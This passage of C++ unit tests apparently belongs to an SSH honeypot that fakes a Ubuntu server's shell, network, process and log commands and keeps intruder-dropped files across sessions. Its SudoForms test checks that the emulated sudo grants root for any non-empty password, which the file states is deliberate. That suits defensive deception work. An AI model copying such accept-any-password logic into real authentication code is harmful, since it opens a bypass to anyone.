    EXPECT_TRUE(contains(out, "TCP:")) << out;
    EXPECT_TRUE(contains(out, "estab")) << out;
    EXPECT_TRUE(contains(out, "Transport")) << out;

    out = deploy.execute("ss -tn sport = :22").output;
    EXPECT_TRUE(contains(out, ":22")) << out;
    EXPECT_FALSE(contains(out, ":80")) << out;
    out = deploy.execute("ss -tn dport = :40000").output;
    EXPECT_TRUE(contains(out, "ESTAB")) << out;
    EXPECT_TRUE(contains(out, "203.0.113.7:40000")) << out;
    out = deploy.execute("ss -tn dst 203.0.113.7").output;
    EXPECT_TRUE(contains(out, "ESTAB")) << out;
    EXPECT_FALSE(contains(out, "LISTEN")) << out;
    out = deploy.execute("ss -tn src 10.0.3.14").output;
    EXPECT_TRUE(contains(out, "10.0.3.14")) << out;
    EXPECT_FALSE(contains(out, "127.0.0.1:5432")) << out;

    out = deploy.execute("ss -ti").output;
    EXPECT_TRUE(contains(out, "cubic") || contains(out, "cwnd")) << out;
    out = deploy.execute("ss -te").output;
    EXPECT_TRUE(contains(out, "ino:")) << out;
    out = deploy.execute("ss -to").output;
    EXPECT_TRUE(contains(out, "timer:")) << out;
    out = deploy.execute("ss -tm").output;
    EXPECT_TRUE(contains(out, "skmem")) << out;
    out = deploy.execute("ss -tp").output;
    EXPECT_TRUE(contains(out, "Peer Address:Port Process")) << out;

    out = deploy.execute("netstat -te").output;
    EXPECT_TRUE(contains(out, "User")) << out;
    EXPECT_TRUE(contains(out, "Inode")) << out;
    out = deploy.execute("netstat -to").output;
    EXPECT_TRUE(contains(out, "Timer")) << out;
    out = deploy.execute("netstat -tW").output;
    EXPECT_TRUE(contains(out, "203.0.113.7:40000")) << out;
    out = deploy.execute("netstat --numeric-ports -t").output;
    EXPECT_TRUE(contains(out, ":22")) << out;
    EXPECT_FALSE(contains(out, ":ssh")) << out;
    out = deploy.execute("netstat --program -t").output;
    EXPECT_TRUE(contains(out, "PID/Program name")) << out;
}

TEST(PersonaRound2, LsofSelectorsAndColumns) {
    auto deploy = make("deploy");
    std::string out = deploy.execute("lsof -iTCP -sTCP:LISTEN").output;
    EXPECT_TRUE(contains(out, "LISTEN")) << out;
    EXPECT_FALSE(contains(out, "ESTABLISHED")) << out;
    out = deploy.execute("lsof -u deploy").output;
    EXPECT_TRUE(contains(out, "node")) << out;
    EXPECT_FALSE(contains(out, "postgres")) << out;
    out = deploy.execute("lsof -i:22").output;
    EXPECT_TRUE(contains(out, ":22") || contains(out, ":ssh")) << out;
    EXPECT_FALSE(contains(out, ":80") || contains(out, ":http")) << out;
    out = deploy.execute("lsof +D /run").output;
    EXPECT_TRUE(contains(out, "/run/systemd/notify")) << out;
    out = deploy.execute("lsof -v").output + deploy.execute("lsof -v").error;
    EXPECT_TRUE(contains(out, "lsof") && (contains(out, "revision") || contains(out, "4."))) << out;

    out = deploy.execute("lsof -i").output;
    // DEVICE is the socket inode, SIZE/OFF is 0t0, NODE is the protocol.
    EXPECT_TRUE(contains(out, "0t0") && contains(out, " TCP ")) << out;
    EXPECT_FALSE(contains(out, "0x0000000000000000")) << out;
    std::set<std::string> fds;
    std::istringstream lines(out);
    std::string line;
    std::getline(lines, line);
    while (std::getline(lines, line)) {
        std::istringstream fields(line);
        std::string command;
        std::string pid;
        std::string user;
        std::string fd;
        if (fields >> command >> pid >> user >> fd) {
            fds.insert(fd);
        }
    }
    EXPECT_GT(fds.size(), 1U) << out;

    const std::string bash_size = deploy.execute("stat -c %s /usr/bin/bash").output;
    out = deploy.execute("lsof").output;
    EXPECT_TRUE(contains(out, "txt")) << out;
    EXPECT_TRUE(contains(out, bash_size.substr(0, bash_size.size() - 1))) << out << bash_size;
}

// A background sleep is Running until it ends; kill %1 ends it and
// wait reports 128+signal; time reports what was waited, not asked.
TEST(PersonaRound2, JobsRunKillWaitAndTime) {
    auto deploy = make("deploy");
    deploy.execute("sleep 30 &");
    std::string out = deploy.execute("jobs").output;
    EXPECT_TRUE(contains(out, "Running")) << out;
    EXPECT_FALSE(contains(out, "Done")) << out;
    out = deploy.execute("jobs -r").output;
    EXPECT_TRUE(contains(out, "Running")) << out;
    auto result = deploy.execute("kill %1; wait %1; echo $?");
    EXPECT_EQ("143\n", result.output) << result.error;
    out = deploy.execute("jobs").output;
    EXPECT_EQ("", out) << out;

    deploy.execute("sleep 0.2 &");
    result = deploy.execute("wait %1; echo $?");
    EXPECT_EQ("0\n", result.output) << result.error;

    // time of a capped sleep: the cap is 15s for one sleep, but a
    // timeout cutting it to 0.2s is what was waited.
    result = deploy.execute("time timeout 0.2 sleep 30");
    EXPECT_TRUE(contains(result.error, "real\t0m0.")) << result.error;
    EXPECT_FALSE(contains(result.error, "0m30")) << result.error;
    EXPECT_FALSE(contains(result.error, "0m15")) << result.error;
}

// xargs -a reads its items from a file; nohup.out belongs to the user.
TEST(PersonaRound2, XargsArgFileAndNohupOwner) {
    auto deploy = make("deploy");
    deploy.execute("printf 'one two\\nthree\\n' > /tmp/items.txt");
    EXPECT_EQ("one two three\n", deploy.execute("xargs -a /tmp/items.txt echo").output);
    EXPECT_EQ("one two three\n", deploy.execute("xargs --arg-file=/tmp/items.txt echo").output);
    auto result = deploy.execute("xargs -a /tmp/nope.txt echo");
    EXPECT_NE(0, result.status);
    EXPECT_TRUE(contains(result.error, "No such file")) << result.error;

    deploy.execute("nohup echo hello");
    const std::string listing = deploy.execute("ls -l nohup.out").output;
    EXPECT_TRUE(contains(listing, "deploy")) << listing;
    EXPECT_FALSE(contains(listing, "root")) << listing;
}

// systemctl verbs that were unknown, journal filters and activity,
// ps selection, pgrep/pidof, ping options and IPv6.
TEST(PersonaRound2, SystemctlJournalPsPing) {
    auto deploy = make("deploy");
    EXPECT_EQ("running\n", deploy.execute("systemctl is-system-running").output);
    std::string out = deploy.execute("systemctl cat ssh").output;
    EXPECT_TRUE(contains(out, "[Unit]")) << out;
    EXPECT_TRUE(contains(out, "ExecStart")) << out;
    out = deploy.execute("systemctl list-timers").output;
    EXPECT_TRUE(contains(out, "NEXT")) << out;
    EXPECT_TRUE(contains(out, ".timer")) << out;
    EXPECT_EQ("multi-user.target\n", deploy.execute("systemctl get-default").output);
    out = deploy.execute("systemctl is-active ssh nginx nope").output;
    EXPECT_EQ("active\nactive\ninactive\n", out) << out;
    out = deploy.execute("systemctl show -p MainPID ssh").output;
    EXPECT_EQ("MainPID=655\n", out) << out;
    out = deploy.execute("systemctl show --property=ActiveState,SubState ssh").output;
    EXPECT_TRUE(contains(out, "ActiveState=active")) << out;
    EXPECT_TRUE(contains(out, "SubState=running")) << out;

    out = deploy.execute("journalctl --disk-usage").output;
    EXPECT_TRUE(contains(out, "Archived and active journals take up")) << out;
    out = deploy.execute("journalctl -p err -n 50 --no-pager").output;
    EXPECT_TRUE(contains(out, "Failed") || contains(out, "error") ||
                contains(out, "-- No entries --"))
        << out;
    out = deploy.execute("journalctl --since today -n 50 --no-pager").output;
    EXPECT_TRUE(contains(out, "sshd") || contains(out, "session")) << out;
    out = deploy.execute("journalctl -f -n 5 --no-pager").output;
    EXPECT_FALSE(out.empty()) << out;
    out = deploy.execute("journalctl -n 50 --no-pager").output;
    EXPECT_TRUE(contains(out, "Accepted") || contains(out, "session opened") ||
                contains(out, "CRON") || contains(out, "deploy"))
        << out;

    out = deploy.execute("ps -u deploy").output;
    EXPECT_TRUE(contains(out, "bash")) << out;
    EXPECT_FALSE(contains(out, "postgres")) << out;
    out = deploy.execute("ps -C sshd").output;
    EXPECT_TRUE(contains(out, "sshd")) << out;
    EXPECT_FALSE(contains(out, "nginx")) << out;
    out = deploy.execute("pgrep sshd").output;
    EXPECT_TRUE(contains(out, "655")) << out;
    out = deploy.execute("pgrep -a nginx").output;
    EXPECT_TRUE(contains(out, "735")) << out;
    EXPECT_TRUE(contains(out, "nginx")) << out;
    EXPECT_TRUE(contains(deploy.execute("pidof sshd").output, "655"));
    out = deploy.execute("ps auxf").output;
    const std::size_t sshd_at = out.find("sshd: deploy");
    const std::size_t bash_at = out.find("-bash");
    ASSERT_NE(std::string::npos, sshd_at) << out;
    ASSERT_NE(std::string::npos, bash_at) << out;
    EXPECT_LT(sshd_at, bash_at) << out;
    EXPECT_TRUE(contains(out, "\\_ -bash") || contains(out, "\\_ ps")) << out;

    out = deploy.execute("ping -c 1 -W 1 127.0.0.1").output;
    EXPECT_TRUE(contains(out, "1 received")) << out;
    out = deploy.execute("ping -c 1 -w 2 127.0.0.1").output;
    EXPECT_TRUE(contains(out, "1 received")) << out;
    out = deploy.execute("ping -q -c 2 127.0.0.1").output;
    EXPECT_FALSE(contains(out, "icmp_seq")) << out;
    EXPECT_TRUE(contains(out, "statistics")) << out;
    out = deploy.execute("ping -c 1 ::1").output;
    EXPECT_TRUE(contains(out, "::1")) << out;
    EXPECT_TRUE(contains(out, "1 received")) << out;
    out = deploy.execute("ping -6 -c 1 localhost").output;
    EXPECT_TRUE(contains(out, "::1")) << out;
    out = deploy.execute("ping -c 1 10.0.3.14").output;
    EXPECT_TRUE(contains(out, "ttl=64")) << out;
    EXPECT_TRUE(contains(out, "time=0.")) << out;
}

// Tree holes and the base commands that were missing.
// Tree holes and base commands checked together, kept in one test.
// NOLINTNEXTLINE(readability-function-cognitive-complexity)
TEST(PersonaRound2, TreeAndBaseCommands) {
    auto deploy = make("deploy");
    for (const char* path : {"/usr/lib/x86_64-linux-gnu",
                             "/usr/local/bin",
                             "/usr/local/lib",
                             "/var/tmp",
                             "/etc/ssl/certs",
                             "/var/lib/postgresql",
                             "/etc/ssh/ssh_host_rsa_key.pub",
                             "/etc/ssh/ssh_host_ecdsa_key.pub",
                             "/etc/ssh/ssh_host_ed25519_key.pub"}) {
        EXPECT_EQ("yes\n", deploy.execute(std::string("[ -e ") + path + " ] && echo yes").output)
            << path;
    }
    EXPECT_EQ("yes\n", deploy.execute("[ -L /etc/localtime ] && echo yes").output);
    EXPECT_TRUE(contains(deploy.execute("cat /etc/nsswitch.conf").output, "passwd:"));
    EXPECT_TRUE(contains(deploy.execute("ls /etc/ssl/certs").output, "ca-certificates.crt"));

    deploy.execute(R"(printf 'a\nb\n' > /tmp/f1; printf 'a\nc\n' > /tmp/f2)");
    EXPECT_TRUE(contains(deploy.execute("du -sh /tmp").output, "/tmp"));
    EXPECT_TRUE(contains(deploy.execute("getent passwd deploy").output, "deploy:x:1000"));
    EXPECT_TRUE(contains(deploy.execute("getent hosts localhost").output, "127.0.0.1"));
    std::string out = deploy.execute("diff /tmp/f1 /tmp/f2; echo $?").output;
    EXPECT_TRUE(contains(out, "< b") && contains(out, "> c")) << out;
    out = deploy.execute("cmp /tmp/f1 /tmp/f2; echo $?").output;
    EXPECT_TRUE(contains(out, "differ")) << out;
    EXPECT_EQ("yes\n", deploy.execute("cmp -s /tmp/f1 /tmp/f1 && echo yes").output);
    for (const char* editor : {"vi", "vim", "nano"}) {
        out = deploy.execute(std::string(editor) + " --version").output;
        EXPECT_FALSE(out.empty()) << editor;
    }
    EXPECT_EQ("a\n", deploy.execute("less /tmp/f1 | head -1").output);
    EXPECT_EQ("a\n", deploy.execute("more /tmp/f1 | head -1").output);
    EXPECT_TRUE(contains(deploy.execute("man ls").output, "LS(1)"));
    out = deploy.execute("mktemp").output;
    EXPECT_TRUE(contains(out, "/tmp/tmp.")) << out;
    EXPECT_EQ("/tmp/f1\n", deploy.execute("realpath /tmp/../tmp/f1").output);
    EXPECT_EQ("ok\n", deploy.execute("flock /tmp/lock echo ok").output);
    EXPECT_TRUE(contains(deploy.execute("script -qec 'echo hi' /dev/null").output, "hi"));
    out = deploy.execute("pstree").output;
    EXPECT_TRUE(contains(out, "systemd") || contains(out, "init")) << out;
    EXPECT_TRUE(contains(deploy.execute("lastlog").output, "Username"));
    EXPECT_EQ("yes\n", deploy.execute("chgrp deploy /tmp/f1 && echo yes").output);
}

// openssl rand differs per call and session, -base64 and list work.
TEST(PersonaRound2, OpensslRand) {
    auto deploy = make("deploy");
    const std::string first = deploy.execute("openssl rand -hex 16").output;
    const std::string second = deploy.execute("openssl rand -hex 16").output;
    EXPECT_NE(first, second);
    auto other = make("deploy");
    EXPECT_NE(first, other.execute("openssl rand -hex 16").output);
    const std::string b64 = deploy.execute("openssl rand -base64 24").output;
    EXPECT_EQ(33U, b64.size()) << b64;
    EXPECT_TRUE(contains(deploy.execute("openssl list -commands").output, "rand"));
    EXPECT_TRUE(contains(deploy.execute("openssl list").output, "commands") ||
                contains(deploy.execute("openssl list").output, "rand"));
}

// sudo -i/-s usage, sudo -u identity; staged password acceptance is
// the design (declared): any non-empty password opens the prompt.
TEST(PersonaRound2, SudoForms) {
    auto deploy = make("deploy");
    // Non-interactive sudo reads the password from stdin (-S); the
    // staged password check accepts any non-empty password, by
    // design: the honeypot wants the command, not the credential.
    std::string out = deploy.execute("echo pw | sudo -S -i whoami").output;
    EXPECT_TRUE(contains(out, "root")) << out;
    out = deploy.execute("sudo -s whoami").output;
    EXPECT_TRUE(contains(out, "root")) << out;
    out = deploy.execute("sudo -u mdias whoami").output;
    EXPECT_TRUE(contains(out, "mdias")) << out;
    out = deploy.execute("sudo -u mdias sh -c 'echo $HOME $USER'").output;
    EXPECT_TRUE(contains(out, "/home/mdias")) << out;
    EXPECT_TRUE(contains(out, "mdias")) << out;
}

// PS1/PS2/alias defaults and history variables.
TEST(PersonaRound2, ShellDefaults) {
    auto deploy = make("deploy");
    std::string out = deploy.execute("echo \"[$PS1] [$PS2]\"").output;
    EXPECT_TRUE(contains(out, "\\u@\\h")) << out;
    EXPECT_TRUE(contains(out, ">")) << out;
    out = deploy.execute("alias ll").output;
    EXPECT_TRUE(contains(out, "ls -alF")) << out;
    out = deploy.execute("echo $HISTSIZE $HISTFILESIZE $HISTFILE").output;
    EXPECT_TRUE(contains(out, "1000")) << out;
    EXPECT_TRUE(contains(out, ".bash_history")) << out;
    EXPECT_TRUE(contains(deploy.execute("cat ~/.bashrc").output, "alias ll"));
}

// dig WHEN format, NS/SOA answers, getent; hostname -I, who -b,
// hostnamectl and lsb_release.
TEST(PersonaRound2, DigAndHostIdentity) {
    auto deploy = make("deploy");
    std::string out = deploy.execute("dig example.com").output;
    EXPECT_TRUE(contains(out, ";; WHEN: ")) << out;
    // WHEN is ctime-like: "Mon Dec 19 03:11:47 UTC 2026"
    const std::size_t when = out.find(";; WHEN: ");
    ASSERT_NE(std::string::npos, when);
    const std::string stamp = out.substr(when + 9, 30);
    EXPECT_TRUE(contains(stamp, "UTC 20")) << stamp;
    out = deploy.execute("dig NS example.com").output;
    EXPECT_TRUE(contains(out, "IN\tNS") || contains(out, "NS\t")) << out;
    out = deploy.execute("dig SOA example.com").output;
    EXPECT_TRUE(contains(out, "SOA")) << out;
    EXPECT_TRUE(contains(out, "2026")) << out;

    out = deploy.execute("hostname -I").output;
    EXPECT_TRUE(contains(out, "10.0.3.14")) << out;
    EXPECT_TRUE(contains(out, "fe80::")) << out;
    out = deploy.execute("who -b").output;
    EXPECT_TRUE(contains(out, "system boot")) << out;
    out = deploy.execute("hostnamectl").output;
    EXPECT_TRUE(contains(out, "srv-web-03")) << out;
    EXPECT_TRUE(contains(out, "Ubuntu")) << out;
    out = deploy.execute("lsb_release -a").output;
    EXPECT_TRUE(contains(out, "Ubuntu")) << out;
    EXPECT_TRUE(contains(out, "22.04")) << out;
    EXPECT_EQ("Ubuntu\n", deploy.execute("lsb_release -is").output);
}

// Cheap lows: df numbers add up, caps speak, while true rc, loadavg.
TEST(PersonaRound2, CheapLows) {
    auto deploy = make("deploy");
    const std::string out = deploy.execute("df -k / | tail -1").output;
    std::istringstream fields(out);
    std::string fs;
    long long total = 0;
    long long used = 0;
    long long avail = 0;
    fields >> fs >> total >> used >> avail;
    EXPECT_GT(total, 0);
    EXPECT_LE(used + avail, total + total / 20) << out;
    EXPECT_GE(used + avail, total - total / 5) << out;
    EXPECT_TRUE(contains(deploy.execute("cat /proc/loadavg").output, "/"));
    // while true ends by the work cap with a status, never a hang:
    // the line stops there, as a fatal expansion error stops it.
    const auto loop = deploy.execute("while true; do :; done");
    EXPECT_NE(0, loop.status);
    // loadavg's last field is a plausible pid, not zero.
    std::istringstream load(deploy.execute("cat /proc/loadavg").output);
    std::string a;
    std::string b;
    std::string c;
    std::string tasks;
    long long last_pid = 0;
    load >> a >> b >> c >> tasks >> last_pid;
    EXPECT_GT(last_pid, 0);
}

// M7: harvest remembers more than top-level /tmp regular files:
// subdirectories, symlinks, the home directory and /dev/shm persist
// across sessions, and a deletion is remembered too. M8: who shows
// the current peer, auth.log never carries a real visitor address.
// Harvest persistence across sessions, kept in one test.
// NOLINTNEXTLINE(readability-function-cognitive-complexity)
TEST(PersonaRound2, HarvestPersistsSubdirLinkHomeAndShm) {
    const auto dir = std::filesystem::temp_directory_path() / "arapuca-round2-harvest";
    std::filesystem::remove_all(dir);
    std::filesystem::create_directories(dir);
    const auto path = dir / "persona-state.txt";
    const auto session = [&path] {
        ShellContext ctx;
        ctx.username = "deploy";
        ctx.cwd = "/home/deploy";
        ctx.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
        ctx.client_address = "203.0.113.7";
        ctx.client_port = 40000;
        ctx.interactive = false;
        ctx.clock = std::make_shared<arapuca::core::PersonaClock>(
            std::make_shared<arapuca::core::PersonaState>(path), "ssh", 443642.71);
        arapuca::ssh::assign_session_pids(ctx, 41122);
        return Shell(registry(), std::move(ctx));
    };
    {
        auto sh = session();
        sh.execute("mkdir -p /tmp/sub && echo deep > /tmp/sub/deep.txt");
        sh.execute("ln -s /tmp/sub/deep.txt /tmp/link1");
        sh.execute("echo home > ~/mark.txt");
        sh.execute("echo shm > /dev/shm/mark");
        EXPECT_TRUE(contains(sh.execute("who").output, "203.0.113.7"));
        EXPECT_FALSE(contains(sh.execute("cat /var/log/auth.log").output, "203.0.113.7"));
    }
    {
        auto sh = session();
        EXPECT_EQ("deep\n", sh.execute("cat /tmp/sub/deep.txt").output);
        EXPECT_EQ("/tmp/sub/deep.txt\n", sh.execute("readlink /tmp/link1").output);
        EXPECT_EQ("deep\n", sh.execute("cat /tmp/link1").output);
        EXPECT_EQ("home\n", sh.execute("cat ~/mark.txt").output);
        EXPECT_EQ("shm\n", sh.execute("cat /dev/shm/mark").output);
        sh.execute("rm /tmp/sub/deep.txt ~/mark.txt");
    }
    {
        auto sh = session();
        EXPECT_TRUE(contains(sh.execute("cat /tmp/sub/deep.txt 2>&1").output, "No such file"));
        EXPECT_TRUE(contains(sh.execute("cat ~/mark.txt 2>&1").output, "No such file"));
        EXPECT_EQ("shm\n", sh.execute("cat /dev/shm/mark").output);
    }
    std::filesystem::remove_all(dir);
}
